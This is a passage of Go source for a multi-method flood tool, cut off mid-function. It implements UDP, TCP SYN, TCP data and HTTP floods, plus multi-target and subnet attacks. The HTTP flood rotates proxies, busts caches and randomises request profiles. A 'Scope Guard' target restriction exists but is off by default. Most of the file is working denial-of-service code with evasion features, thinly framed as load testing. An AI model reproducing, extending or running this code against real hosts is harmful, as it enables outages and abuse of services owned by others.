package main

import (
	"bufio"
	"crypto/rand"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"os/exec"
	"os/signal"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

// Terminal colors
const (
	colorReset  = "\033[0m"
	colorRed    = "\033[31m"
	colorGreen  = "\033[32m"
	colorYellow = "\033[33m"
	colorBlue   = "\033[34m"
	colorCyan   = "\033[36m"
	colorPurple = "\033[35m"
	colorWhite  = "\033[37m"
)

// Proxy info
type Proxy struct {
	Address   string    `json:"address"`
	Username  string    `json:"username,omitempty"`
	Password  string    `json:"password,omitempty"`
	Type      string    `json:"type"`
	Country   string    `json:"country,omitempty"`
	Speed     string    `json:"speed,omitempty"`
	LastTest  time.Time `json:"last_test,omitempty"`
	Working   bool      `json:"working"`
	FailCount int       `json:"-"`
}

// Stats tracker
type AttackStats struct {
	StartTime     time.Time
	EndTime       time.Time
	PacketsSent   int64
	BytesSent     int64
	Errors        int64
	CurrentSpeed  int64
	AverageSpeed  int64
	TotalDuration time.Duration
}

// Config settings
type Config struct {
	ProxyList          []Proxy  `json:"proxies"`
	AttackTimeout      int      `json:"attack_timeout"`
	MultiThreadEnabled bool     `json:"multi_thread_enabled"`
	ThreadCount        int      `json:"thread_count"`
	PacketSize        int      `json:"packet_size"`
	AutoRefresh       bool     `json:"auto_refresh"`
	SaveLogs          bool     `json:"save_logs"`
	BypassFirewall    bool     `json:"bypass_firewall"`
	MaxSubnetThreads  int      `json:"max_subnet_threads"`
	ScanTimeout       int      `json:"scan_timeout"`
	ScopeGuardEnabled bool     `json:"scope_guard_enabled"`
	AllowPrivateOnly  bool     `json:"allow_private_only"`
	AllowedCIDRs      []string `json:"allowed_cidrs,omitempty"`
	RateLimitRPS      int      `json:"rate_limit_rps"`
	RampUpSeconds     int      `json:"ramp_up_seconds"`
	HTTPProfile       string   `json:"http_profile"`
	SelectedAgents    []string `json:"selected_agents,omitempty"`
	AgentOrder        string   `json:"agent_order,omitempty"`
	CustomUserAgent   string   `json:"custom_user_agent,omitempty"`
	HTTPMethod        string            `json:"http_method,omitempty"`
	CacheBust         bool              `json:"cache_bust"`
	TargetPaths       []string          `json:"target_paths,omitempty"`
	CustomHeaders     map[string]string `json:"custom_headers,omitempty"`
	BurstEnabled      bool              `json:"burst_enabled"`
	BurstWindowSec    int               `json:"burst_window_sec"`
	BurstCooldownSec  int               `json:"burst_cooldown_sec"`
	ScenarioSpec      string            `json:"scenario_spec,omitempty"`
	ConnectIP         string            `json:"connect_ip,omitempty"`
	RequestBody       string            `json:"request_body,omitempty"`
	StepRPS           int               `json:"step_rps,omitempty"`
	StepIntervalSec   int               `json:"step_interval_sec,omitempty"`
	MaxErrorRate      float64           `json:"max_error_rate,omitempty"`
	MaxP95Ms          float64           `json:"max_p95_ms,omitempty"`
	CookieJarEnabled  bool              `json:"cookie_jar_enabled,omitempty"`
	ExpectStatus      int               `json:"expect_status,omitempty"`
	ExpectText        string            `json:"expect_text,omitempty"`
}

// Global vars
var (
	proxyList        []Proxy
	proxyIndex       int32 = 0
	useProxy         bool  = false
	proxyMutex       sync.Mutex
	lastUpdate       time.Time
	protocolType     string = "all"
	attackStats      AttackStats
	statsMutex       sync.Mutex
	config           Config
	activeConfigPath string = "config.json"
	stopAttackFlag   atomic.Bool
	pauseAttack      bool = false
	pauseMutex       sync.Mutex
	results          []string
	resultMutex      sync.Mutex
)

func isStopped() bool {
	return stopAttackFlag.Load()
}

func setStopped(v bool) {
	stopAttackFlag.Store(v)
}

// ============ PRINT FUNCTIONS ============

func printColor(color, message string) {
	fmt.Print(color + message + colorReset)
}

func info(message string) {
	printColor(colorCyan, "[*] "+message+"\n")
}

func success(message string) {
	printColor(colorGreen, "[+] "+message+"\n")
}

func errorMsg(message string) {
	printColor(colorRed, "[!] "+message+"\n")
}

func warning(message string) {
	printColor(colorYellow, "[⚠] "+message+"\n")
}

// ============ CORE HELPERS ============

// Check if file/folder exists
func Exists(path string) bool {
	_, err := os.Stat(path)
	if err == nil {
		return true
	}
	if os.IsNotExist(err) {
		return false
	}
	return false
}

// Run shell command and get output
func Shellout(command string) (string, error) {
	var stdout, stderr strings.Builder

	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.Command("cmd", "/c", command)
	} else {
		cmd = exec.Command("sh", "-c", command)
	}

	cmd.Stdout = &stdout
	cmd.Stderr = &stderr

	err := cmd.Run()
	if err != nil {
		return stderr.String(), fmt.Errorf("command execution failed: %v, stderr: %s", err, stderr.String())
	}

	return stdout.String(), nil
}

// Run shell command with live output
func ShelloutLive(command string) error {
	var cmd *exec.Cmd
	if runtime.GOOS == "windows" {
		cmd = exec.Command("cmd", "/c", command)
	} else {
		cmd = exec.Command("sh", "-c", command)
	}

	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr

	err := cmd.Run()
	if err != nil {
		return fmt.Errorf("command execution failed: %v", err)
	}

	return nil
}

// Run multiple shell commands
func ShelloutMultiple(commands []string) ([]string, error) {
	var results []string

	for _, cmd := range commands {
		output, err := Shellout(cmd)
		if err != nil {
			return results, fmt.Errorf("command '%s' execution failed: %v", cmd, err)
		}
		results = append(results, output)
	}

	return results, nil
}

// ============ FILE OPS ============

// Save attack results
func saveResults(filename string) error {
	resultMutex.Lock()
	defer resultMutex.Unlock()

	content := strings.Join(results, "\n")
	err := os.WriteFile(filename, []byte(content), 0644)
	if err != nil {
		return fmt.Errorf("failed to save results: %v", err)
	}

	success(fmt.Sprintf("Results saved to '%s'", filename))
	return nil
}

// Add to result log
func addResult(result string) {
	resultMutex.Lock()
	defer resultMutex.Unlock()

	results = append(results, fmt.Sprintf("[%s] %s", time.Now().Format("2006-01-02 15:04:05"), result))
}

// Load config file
func loadConfig(filename string) error {
	if !Exists(filename) {
		// Create default config (ScopeGuardEnabled is false by default)
		config = Config{
			AttackTimeout:      60,
			MultiThreadEnabled: false,
			ThreadCount:        10,
			PacketSize:        1024,
			AutoRefresh:       true,
			SaveLogs:          true,
			BypassFirewall:    false,
			MaxSubnetThreads:  20,
			ScanTimeout:       1000,
			ScopeGuardEnabled: false,
			AllowPrivateOnly:  false,
			RateLimitRPS:      0,
			RampUpSeconds:     0,
			HTTPProfile:       ProfileNormal,
			AgentOrder:        "random",
			HTTPMethod:        "GET",
			CacheBust:         false,
		}
		return saveConfig(filename)
	}

	data, err := os.ReadFile(filename)
	if err != nil {
		return fmt.Errorf("failed to read config: %v", err)
	}

	err = json.Unmarshal(data, &config)
	if err != nil {
		return fmt.Errorf("failed to parse config JSON: %v", err)
	}

	if config.ThreadCount <= 0 {
		config.ThreadCount = 10
	}
	if config.PacketSize <= 0 {
		config.PacketSize = 1024
	}
	if config.MaxSubnetThreads <= 0 {
		config.MaxSubnetThreads = 20
	}
	if config.ScanTimeout <= 0 {
		config.ScanTimeout = 1000
	}

	if len(config.ProxyList) > 0 {
		proxyMutex.Lock()
		proxyList = make([]Proxy, len(config.ProxyList))
		copy(proxyList, config.ProxyList)
		useProxy = true
		proxyMutex.Unlock()
		info(fmt.Sprintf("Loaded %d proxies from %s", len(config.ProxyList), filename))
	}

	success("Config loaded successfully")
	return nil
}

// Save config file
func saveConfig(filename string) error {
	data, err := json.MarshalIndent(config, "", "  ")
	if err != nil {
		return fmt.Errorf("failed to create config JSON: %v", err)
	}

	err = os.WriteFile(filename, data, 0644)
	if err != nil {
		return fmt.Errorf("failed to save config: %v", err)
	}

	success(fmt.Sprintf("Config saved to '%s'", filename))
	return nil
}

// ============ STATS ============

// Update attack stats
func updateStats(packets int64, bytes int64) {
	atomic.AddInt64(&liveMetrics.PacketsSent, packets)
	atomic.AddInt64(&liveMetrics.BytesSent, bytes)

	statsMutex.Lock()
	attackStats.PacketsSent += packets
	attackStats.BytesSent += bytes
	statsMutex.Unlock()
}

// Show attack stats
func showStats() {
	statsMutex.Lock()
	defer statsMutex.Unlock()

	if attackStats.StartTime.IsZero() {
		info("No test has been run yet.")
		return
	}

	fmt.Println("\n" + strings.Repeat("=", 50))
	printColor(colorCyan, "📊 Attack Statistics\n")
	fmt.Printf("Packets Sent: %d\n", attackStats.PacketsSent)
	fmt.Printf("Bytes Sent: %d (%.2f MB)\n", attackStats.BytesSent, float64(attackStats.BytesSent)/1024/1024)
	fmt.Printf("Errors: %d\n", attackStats.Errors)
	fmt.Printf("Duration: %v\n", time.Since(attackStats.StartTime))

	if attackStats.PacketsSent > 0 {
		speed := float64(attackStats.PacketsSent) / time.Since(attackStats.StartTime).Seconds()
		fmt.Printf("Speed: %.2f packets/second\n", speed)
	}
	fmt.Println(strings.Repeat("=", 50))
}

// Pause attack
func pauseAttackFunc() {
	pauseMutex.Lock()
	pauseAttack = true
	pauseMutex.Unlock()
	info("⏸️ Attack paused. Press 'r' to resume.")
}

// Resume attack
func resumeAttackFunc() {
	pauseMutex.Lock()
	pauseAttack = false
	pauseMutex.Unlock()
	info("▶️ Attack resumed.")
}

// Random IP for spoofing
func generateRandomIP() string {
	ip := make([]byte, 4)
	rand.Read(ip)
	return fmt.Sprintf("%d.%d.%d.%d", ip[0], ip[1], ip[2], ip[3])
}

// ============ FLOOD METHODS ============

// UDP flood with fixed payload
// getWorkerCount returns 1 in single-thread mode, or config.ThreadCount when multi-threading is enabled.
func getWorkerCount() int {
	if !config.MultiThreadEnabled {
		return 1
	}
	if config.ThreadCount <= 0 {
		return 10
	}
	return config.ThreadCount
}

// runUDPFloodWorkers runs a multi-threaded UDP flood loop across getWorkerCount() workers.
func runUDPFloodWorkers(ip string, port int, duration int, packetSize int, methodName string, label string, perPacketDial bool, randomPayload bool) {
	if ok, reason := isTargetAllowed(ip); !ok {
		errorMsg(fmt.Sprintf("Scope Guard blocked %s: %s", ip, reason))
		return
	}
	if packetSize <= 0 {
		packetSize = 1024
	}
	addr := net.JoinHostPort(ip, strconv.Itoa(port))
	var udpAddr *net.UDPAddr
	if !perPacketDial {
		var err error
		udpAddr, err = net.ResolveUDPAddr("udp", addr)
		if err != nil {
			errorMsg(fmt.Sprintf("Invalid UDP target %s: %v", addr, err))
			return
		}
	}

	var plainPayload []byte
	if !randomPayload {
		plainPayload = make([]byte, packetSize)
		for i := range plainPayload {
			plainPayload[i] = 'A'
		}
	}

	workerCount := getWorkerCount()

	ctx, cancel := startTestContext(addr, methodName, duration)
	defer cancel()
	rl := NewRateLimiter(config.RateLimitRPS, config.RampUpSeconds)
	var packetCount int64

	info(fmt.Sprintf("%s started: %s:%d, Packet size: %d bytes, Threads: %d, Duration: %d seconds",
		label, ip, port, packetSize, workerCount, duration))
	addResult(fmt.Sprintf("%s started: %s:%d (threads: %d)", label, ip, port, workerCount))

	var wg sync.WaitGroup
	for i := 0; i < workerCount; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()

			var sharedConn *net.UDPConn
			if !perPacketDial {
				var err error
				sharedConn, err = net.DialUDP("udp", nil, udpAddr)
				if err != nil {
					atomic.AddInt64(&attackStats.Errors, 1)
					atomic.AddInt64(&liveMetrics.Errors, 1)
					return
				}
				defer sharedConn.Close()
			}

			var localRandBuf []byte
			if randomPayload {
				localRandBuf = make([]byte, packetSize)
			}

			for ctx.Err() == nil && !isStopped() {
				pauseMutex.Lock()
				if pauseAttack {
					pauseMutex.Unlock()
					time.Sleep(500 * time.Millisecond)
					continue
				}
				pauseMutex.Unlock()

				if !rl.Wait(ctx) {
					break
				}

				payload := plainPayload
				if randomPayload {
					_, _ = rand.Read(localRandBuf)
					payload = localRandBuf
				}

				t0 := time.Now()
				if perPacketDial {
					conn, err := net.DialTimeout("udp", addr, 1*time.Second)
					if err != nil {
						checkSocketExhaustionErr(err)
						recordLatency(time.Since(t0))
						atomic.AddInt64(&attackStats.Errors, 1)
						atomic.AddInt64(&liveMetrics.Errors, 1)
						continue
					}
					_, werr := conn.Write(payload)
					conn.Close()
					recordLatency(time.Since(t0))
					if werr != nil {
						atomic.AddInt64(&attackStats.Errors, 1)
						atomic.AddInt64(&liveMetrics.Errors, 1)
						continue
					}
				} else {
					_, err := sharedConn.Write(payload)
					recordLatency(time.Since(t0))
					if err != nil {
						checkSocketExhaustionErr(err)
						atomic.AddInt64(&attackStats.Errors, 1)
						atomic.AddInt64(&liveMetrics.Errors, 1)
						break
					}
				}

				atomic.AddInt64(&packetCount, 1)
				updateStats(1, int64(packetSize))
			}
		}()
	}

	wg.Wait()
	total := atomic.LoadInt64(&packetCount)
	snap := finishLiveMetrics()
	success(fmt.Sprintf("%s finished! Total packets: %d", label, total))
	printMetricsSummary(snap)
	addResult(fmt.Sprintf("%s finished: %d packets", label, total))
}

// UDP flood with plain payload (multi-threaded)
func udpPlainFlood(ip string, port int, duration int, packetSize int) {
	runUDPFloodWorkers(ip, port, duration, packetSize, "udp-plain", "UDP Plain flood", false, false)
}

// UDP flood with random payload (multi-threaded)
func udpRandomFlood(ip string, port int, duration int, packetSize int) {
	runUDPFloodWorkers(ip, port, duration, packetSize, "udp-random", "UDP Random flood", false, true)
}

// UDP flood with randomized payload per packet (multi-threaded)
func udpSpoofFlood(ip string, port int, duration int, packetSize int) {
	runUDPFloodWorkers(ip, port, duration, packetSize, "udp-spoof", "UDP Spoof flood", true, true)
}

// TCP SYN flood single thread
func tcpSynFloodSingle(ip string, port int, duration int) {
	if ok, reason := isTargetAllowed(ip); !ok {
		errorMsg(fmt.Sprintf("Scope Guard blocked %s: %s", ip, reason))
		return
	}
	addr := net.JoinHostPort(ip, strconv.Itoa(port))
	ctx, cancel := startTestContext(addr, "tcp-syn-single", duration)
	defer cancel()
	rl := NewRateLimiter(config.RateLimitRPS, config.RampUpSeconds)
	var packetCount int64 = 0

	info(fmt.Sprintf("TCP SYN flood started: %s:%d, Duration: %d seconds", ip, port, duration))
	addResult(fmt.Sprintf("TCP SYN flood started: %s:%d", ip, port))

	for ctx.Err() == nil && !isStopped() {
		pauseMutex.Lock()
		if pauseAttack {
			pauseMutex.Unlock()
			time.Sleep(500 * time.Millisecond)
			continue
		}
		pauseMutex.Unlock()

		if !rl.Wait(ctx) {
			break
		}

		t0 := time.Now()
		conn, err := net.DialTimeout("tcp", addr, 1*time.Second)
		recordLatency(time.Since(t0))
		if err == nil {
			conn.Close()
		} else {
			atomic.AddInt64(&attackStats.Errors, 1)
			atomic.AddInt64(&liveMetrics.Errors, 1)
		}
		atomic.AddInt64(&packetCount, 1)
		updateStats(1, 40)
	}

	snap := finishLiveMetrics()
	success(fmt.Sprintf("TCP SYN flood finished! Total SYN packets: %d", atomic.LoadInt64(&packetCount)))
	printMetricsSummary(snap)
	addResult(fmt.Sprintf("TCP SYN flood finished: %d packets", packetCount))
}

// TCP SYN flood multi-threaded
func tcpSynFloodMulti(ip string, port int, duration int) {
	if ok, reason := isTargetAllowed(ip); !ok {
		errorMsg(fmt.Sprintf("Scope Guard blocked %s: %s", ip, reason))
		return
	}
	addr := net.JoinHostPort(ip, strconv.Itoa(port))
	ctx, cancel := startTestContext(addr, "tcp-syn-multi", duration)
	defer cancel()
	rl := NewRateLimiter(config.RateLimitRPS, config.RampUpSeconds)
	var packetCount int64 = 0
	var wg sync.WaitGroup

	info(fmt.Sprintf("TCP SYN flood (Multi-threaded) started: %s:%d, Duration: %d seconds", ip, port, duration))
	addResult(fmt.Sprintf("TCP SYN flood (Multi) started: %s:%d", ip, port))

	workerCount := getWorkerCount()
	for i := 0; i < workerCount; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for ctx.Err() == nil && !isStopped() {
				pauseMutex.Lock()
				if pauseAttack {
					pauseMutex.Unlock()
					time.Sleep(500 * time.Millisecond)
					continue
				}
				pauseMutex.Unlock()

				if !rl.Wait(ctx) {
					break
				}

				t0 := time.Now()
				conn, err := net.DialTimeout("tcp", addr, 1*time.Second)
				recordLatency(time.Since(t0))
				if err == nil {
					conn.Close()
				} else {
					atomic.AddInt64(&attackStats.Errors, 1)
					atomic.AddInt64(&liveMetrics.Errors, 1)
				}
				atomic.AddInt64(&packetCount, 1)
				updateStats(1, 40)
			}
		}()
	}

	wg.Wait()
	snap := finishLiveMetrics()
	success(fmt.Sprintf("TCP SYN flood (Multi-threaded) finished! Total SYN packets: %d", atomic.LoadInt64(&packetCount)))
	printMetricsSummary(snap)
	addResult(fmt.Sprintf("TCP SYN flood (Multi) finished: %d packets", packetCount))
}

// TCP data flood single thread
func tcpDataFloodSingle(ip string, port int, duration int, packetSize int) {
	if ok, reason := isTargetAllowed(ip); !ok {
		errorMsg(fmt.Sprintf("Scope Guard blocked %s: %s", ip, reason))
		return
	}
	addr := net.JoinHostPort(ip, strconv.Itoa(port))
	conn, err := net.DialTimeout("tcp", addr, 5*time.Second)
	if err != nil {
		errorMsg(fmt.Sprintf("TCP connection failed: %v", err))
		return
	}
	defer conn.Close()

	payload := make([]byte, packetSize)
	rand.Read(payload)

	ctx, cancel := startTestContext(addr, "tcp-data-single", duration)
	defer cancel()
	rl := NewRateLimiter(config.RateLimitRPS, config.RampUpSeconds)
	var packetCount int64 = 0

	info(fmt.Sprintf("TCP Data flood started: %s:%d, Packet size: %d bytes, Duration: %d seconds", ip, port, packetSize, duration))
	addResult(fmt.Sprintf("TCP Data flood started: %s:%d", ip, port))

	for ctx.Err() == nil && !isStopped() {
		pauseMutex.Lock()
		if pauseAttack {
			pauseMutex.Unlock()
			time.Sleep(500 * time.Millisecond)
			continue
		}
		pauseMutex.Unlock()

		if !rl.Wait(ctx) {
			break
		}

		t0 := time.Now()
		_, err := conn.Write(payload)
		recordLatency(time.Since(t0))
		if err != nil {
			atomic.AddInt64(&attackStats.Errors, 1)
			atomic.AddInt64(&liveMetrics.Errors, 1)
			break
		}
		atomic.AddInt64(&packetCount, 1)
		updateStats(1, int64(packetSize))
	}

	snap := finishLiveMetrics()
	success(fmt.Sprintf("TCP Data flood finished! Total packets: %d", atomic.LoadInt64(&packetCount)))
	printMetricsSummary(snap)
	addResult(fmt.Sprintf("TCP Data flood finished: %d packets", packetCount))
}

// TCP data flood multi-threaded
func tcpDataFloodMulti(ip string, port int, duration int, packetSize int) {
	if ok, reason := isTargetAllowed(ip); !ok {
		errorMsg(fmt.Sprintf("Scope Guard blocked %s: %s", ip, reason))
		return
	}
	addr := net.JoinHostPort(ip, strconv.Itoa(port))
	ctx, cancel := startTestContext(addr, "tcp-data-multi", duration)
	defer cancel()
	rl := NewRateLimiter(config.RateLimitRPS, config.RampUpSeconds)
	var packetCount int64 = 0
	var wg sync.WaitGroup

	info(fmt.Sprintf("TCP Data flood (Multi-threaded) started: %s:%d, Packet size: %d bytes, Duration: %d seconds", ip, port, packetSize, duration))
	addResult(fmt.Sprintf("TCP Data flood (Multi) started: %s:%d", ip, port))

	workerCount := getWorkerCount()
	for i := 0; i < workerCount; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()

			conn, err := net.DialTimeout("tcp", addr, 5*time.Second)
			if err != nil {
				atomic.AddInt64(&liveMetrics.Errors, 1)
				return
			}
			defer conn.Close()

			payload := make([]byte, packetSize)
			rand.Read(payload)

			for ctx.Err() == nil && !isStopped() {
				pauseMutex.Lock()
				if pauseAttack {
					pauseMutex.Unlock()
					time.Sleep(500 * time.Millisecond)
					continue
				}
				pauseMutex.Unlock()

				if !rl.Wait(ctx) {
					break
				}

				t0 := time.Now()
				_, err := conn.Write(payload)
				recordLatency(time.Since(t0))
				if err != nil {
					atomic.AddInt64(&attackStats.Errors, 1)
					atomic.AddInt64(&liveMetrics.Errors, 1)
					break
				}
				atomic.AddInt64(&packetCount, 1)
				updateStats(1, int64(packetSize))
			}
		}()
	}

	wg.Wait()
	snap := finishLiveMetrics()
	success(fmt.Sprintf("TCP Data flood (Multi-threaded) finished! Total packets: %d", atomic.LoadInt64(&packetCount)))
	printMetricsSummary(snap)
	addResult(fmt.Sprintf("TCP Data flood (Multi) finished: %d packets", packetCount))
}

// resolveTargetToIP returns an IP directly if target is an IP, or resolves a domain/URL to an IPv4/IPv6 address.
func resolveTargetToIP(target string) (string, error) {
	host := extractHost(target)
	if host == "" {
		return "", fmt.Errorf("empty target")
	}
	if ip := net.ParseIP(host); ip != nil {
		return ip.String(), nil
	}
	ips, err := net.LookupIP(host)
	if err != nil || len(ips) == 0 {
		return "", fmt.Errorf("failed to resolve %q: %v", host, err)
	}
	for _, ip := range ips {
		if v4 := ip.To4(); v4 != nil {
			info(fmt.Sprintf("Resolved %s -> %s", host, v4.String()))
			return v4.String(), nil
		}
	}
	info(fmt.Sprintf("Resolved %s -> %s", host, ips[0].String()))
	return ips[0].String(), nil
}

// parsePathsSpec parses comma-separated paths or a newline-delimited paths file.
func parsePathsSpec(spec string) ([]string, error) {
	spec = strings.TrimSpace(spec)
	if spec == "" {
		return nil, nil
	}
	var raw []string
	if Exists(spec) {
		data, err := os.ReadFile(spec)
		if err != nil {
			return nil, fmt.Errorf("failed to read paths file: %w", err)
		}
		for _, line := range strings.Split(string(data), "\n") {
			line = strings.TrimSpace(line)
			if line != "" && !strings.HasPrefix(line, "#") {
				raw = append(raw, line)
			}
		}
	} else {
		for _, p := range strings.Split(spec, ",") {
			p = strings.TrimSpace(p)
			if p != "" {
				raw = append(raw, p)
			}
		}
	}
	for i, p := range raw {
		if !strings.HasPrefix(p, "/") {
			raw[i] = "/" + p
		}
	}
	return raw, nil
}

// buildHTTPTargetURL applies optional multi-path rotation and cache-busting query param.
func buildHTTPTargetURL(baseURL string, paths []string, cacheBust bool, seq int) string {
	target := baseURL
	if len(paths) > 0 {
		idx := seq % len(paths)
		if idx < 0 {
			idx = -idx
		}
		chosenPath := paths[idx]
		if u, err := url.Parse(baseURL); err == nil {
			if qIdx := strings.Index(chosenPath, "?"); qIdx >= 0 {
				u.Path = chosenPath[:qIdx]
				u.RawQuery = chosenPath[qIdx+1:]
			} else {
				u.Path = chosenPath
			}
			target = u.String()
		}
	}
	if !cacheBust {
		return target
	}
	sep := "?"
	if strings.Contains(target, "?") {
		sep = "&"
	}
	return fmt.Sprintf("%s%s_cb=%d_%d", target, sep, time.Now().UnixNano(), seq)
}

// HTTP flood with proxy support, rate limiting, ramp-up, HTTP methods, cache-busting, & WAF metrics
func httpFlood(urlStr string, duration int) {
	if ok, reason := isTargetAllowed(urlStr); !ok {
		errorMsg(fmt.Sprintf("Scope Guard blocked %s: %s", urlStr, reason))
		return
	}

	httpMethod := strings.ToUpper(strings.TrimSpace(config.HTTPMethod))
	if httpMethod != http.MethodGet && httpMethod != http.MethodHead && httpMethod != http.MethodPost && httpMethod != http.MethodPut && httpMethod != http.MethodPatch {
		httpMethod = http.MethodGet
	}

	var scenarioSteps []WeightedStep
	if strings.TrimSpace(config.ScenarioSpec) != "" {
		if parsed, err := parseWeightedScenario(config.ScenarioSpec); err != nil {
			errorMsg(fmt.Sprintf("Invalid scenario spec: %v", err))
			return
		} else {
			scenarioSteps = parsed
		}
	}

	ctx, cancel := startTestContext(urlStr, "http-"+strings.ToLower(httpMethod), duration)
	defer cancel()
	rl := NewRateLimiter(config.RateLimitRPS, config.RampUpSeconds)

	if useProxy {
		go func() {
			ticker := time.NewTicker(5 * time.Minute)
			defer ticker.Stop()
			for {
				select {
				case <-ctx.Done():
					return
				case <-ticker.C:
					if config.AutoRefresh {
						info("Refreshing proxy list...")
						if err := refreshActiveProxies(); err != nil {
							errorMsg(fmt.Sprintf("Proxy refresh failed: %v", err))
						}
					}
				}
			}
		}()
	}

	var requestCount int64 = 0
	var wg sync.WaitGroup

	if useProxy {
		info(fmt.Sprintf("HTTP %s flood started with %d proxies (Profile: %s, CacheBust: %t, RPS: %d, Ramp: %ds)",
			httpMethod, len(proxyList), normalizeHTTPProfile(config.HTTPProfile), config.CacheBust, config.RateLimitRPS, config.RampUpSeconds))
	} else {
		info(fmt.Sprintf("HTTP %s flood started without proxies (Profile: %s, CacheBust: %t, RPS: %d, Ramp: %ds)",
			httpMethod, normalizeHTTPProfile(config.HTTPProfile), config.CacheBust, config.RateLimitRPS, config.RampUpSeconds))
	}
	addResult(fmt.Sprintf("HTTP %s flood started: %s", httpMethod, urlStr))

	workerCount := getWorkerCount()
	sharedClient := getHTTPClient()
	useProxyPool := isProxyEnabled()
	for i := 0; i < workerCount; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()

			client := sharedClient
			var usedProxy *Proxy
			if useProxyPool {
				client, usedProxy = getHTTPClientWithProxy()
			}
			var workerJar http.CookieJar
			if config.CookieJarEnabled {
				if j, jerr := cookiejar.New(nil); jerr == nil {
					workerJar = j
					cloned := *client
					cloned.Jar = workerJar
					client = &cloned
				}
			}

			for ctx.Err() == nil && !isStopped() {
				pauseMutex.Lock()
				if pauseAttack {
					pauseMutex.Unlock()
					time.Sleep(500 * time.Millisecond)
					continue
				}
				pauseMutex.Unlock()

				if !rl.Wait(ctx) {
					break
				}

				if useProxyPool {
					client, usedProxy = getHTTPClientWithProxy()
					if workerJar != nil {
						cloned := *client
						cloned.Jar = workerJar
						client = &cloned
					}
				}

				t0 := time.Now()
				seq := int(atomic.AddInt64(&requestCount, 1))
				reqMethod := httpMethod
				pathsForReq := config.TargetPaths
				if len(scenarioSteps) > 0 {
					step := pickWeightedStep(scenarioSteps, seq)
					reqMethod = step.Method
					pathsForReq = []string{step.Path}
				}
				targetURL := expandRequestTemplate(buildHTTPTargetURL(urlStr, pathsForReq, config.CacheBust, seq), seq)
				var bodyReader io.Reader
				if reqMethod == http.MethodPost || reqMethod == http.MethodPut || reqMethod == http.MethodPatch {
					payload := config.RequestBody
					if payload == "" {
						payload = fmt.Sprintf(`{"test":true,"seq":%d}`, seq)
					} else {
						payload = expandRequestTemplate(payload, seq)
					}
					bodyReader = strings.NewReader(payload)
				}
				req, reqErr := http.NewRequestWithContext(ctx, reqMethod, targetURL, bodyReader)
				var resp *http.Response
				var err error
				if reqErr != nil {
					err = reqErr
				} else {
					if bodyReader != nil {
						req.Header.Set("Content-Type", "application/json")
						if workerJar != nil {
							for _, ck := range workerJar.Cookies(req.URL) {
								if strings.EqualFold(ck.Name, "XSRF-TOKEN") && ck.Value != "" {
									if decoded, uerr := url.QueryUnescape(ck.Value); uerr == nil {
										req.Header.Set("X-XSRF-TOKEN", decoded)
									} else {
										req.Header.Set("X-XSRF-TOKEN", ck.Value)
									}
									break
								}
							}
						}
					}
					applyHTTPProfile(req, config.HTTPProfile, config.CustomUserAgent, seq)
					for k, v := range config.CustomHeaders {
						if strings.EqualFold(k, "Host") {
							req.Host = v
						} else {
							req.Header.Set(k, v)
						}
					}
					resp, err = client.Do(req)
				}
				recordLatency(time.Since(t0))

				if err == nil {
					recordProxyResult(usedProxy, true)
					recordHTTPResponse(resp)
					assertionFailed := false
					if config.ExpectStatus > 0 && resp.StatusCode != config.ExpectStatus {
						assertionFailed = true
					}
					if config.ExpectText != "" {
						bodyBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 32*1024))
						if !strings.Contains(string(bodyBytes), config.ExpectText) {
							assertionFailed = true
						}
					} else {
						io.Copy(io.Discard, resp.Body)
					}
					resp.Body.Close()
					if assertionFailed {
						atomic.AddInt64(&attackStats.Errors, 1)
						atomic.AddInt64(&liveMetrics.Errors, 1)
					}
				} else if ctx.Err() == nil {
					checkSocketExhaustionErr(err)
					recordProxyResult(usedProxy, false)
					atomic.AddInt64(&attackStats.Errors, 1)
					atomic.AddInt64(&liveMetrics.Errors, 1)
					if nerr, ok := err.(net.Error); ok && nerr.Timeout() {
						atomic.AddInt64(&liveMetrics.Timeouts, 1)
					}
				}
				updateStats(1, 512)
			}
		}()
	}

	wg.Wait()
	snap := finishLiveMetrics()
	success(fmt.Sprintf("HTTP flood finished! Total requests: %d", atomic.LoadInt64(&requestCount)))
	printMetricsSummary(snap)
	addResult(fmt.Sprintf("HTTP flood finished: %d requests", requestCount))
}

// Attack multiple targets
func multiTargetAttack(targets []string, port int, duration int, packetSize int) {
	if ok, reason := checkTargetsAllowed(targets); !ok {
		errorMsg(fmt.Sprintf("Scope Guard blocked multi-target attack: %s", reason))
		return
	}
	info(fmt.Sprintf("Starting attack on %d targets", len(targets)))
	addResult(fmt.Sprintf("Multi-target attack started: %d targets", len(targets)))

	var wg sync.WaitGroup
	for _, target := range targets {
		wg.Add(1)
		go func(t string) {
			defer wg.Done()
			info(fmt.Sprintf("Attacking target: %s:%d", t, port))
			udpPlainFlood(t, port, duration, packetSize)
		}(target)
	}

	wg.Wait()
	success("All targets attacked successfully")
	addResult("Multi-target attack finished")
}

// ============ SUBNET ATTACK FUNCTIONS ============

// ParseCIDR - Parse CIDR and return all usable host IPs in range
func ParseCIDR(cidr string) ([]string, error) {
	_, ipnet, err := net.ParseCIDR(cidr)
	if err != nil {
		return nil, fmt.Errorf("invalid CIDR format: %v", err)
	}

	ip := ipnet.IP.Mask(ipnet.Mask)
	ones, bits := ipnet.Mask.Size()
	hostBits := bits - ones
	if hostBits > 16 {
		return nil, fmt.Errorf("subnet /%d is too large (%d host bits); max supported is /%d", ones, hostBits, bits-16)
	}

	totalIPs := 1 << hostBits
	if totalIPs <= 2 {
		var ips []string
		for i := 0; i < totalIPs; i++ {
			nextIP := make(net.IP, len(ip))
			copy(nextIP, ip)
			carry := i
			for j := len(nextIP) - 1; j >= 0 && carry > 0; j-- {
				sum := int(nextIP[j]) + carry
				nextIP[j] = byte(sum % 256)
				carry = sum / 256
			}
			ips = append(ips, nextIP.String())
		}
		return ips, nil
	}

	var ips []string
	// First IP is network address, last is broadcast
	for i := 1; i < totalIPs-1; i++ {
		nextIP := make(net.IP, len(ip))
		copy(nextIP, ip)

		// Add i to the IP address
		carry := i
		for j := len(nextIP) - 1; j >= 0 && carry > 0; j-- {
			sum := int(nextIP[j]) + carry
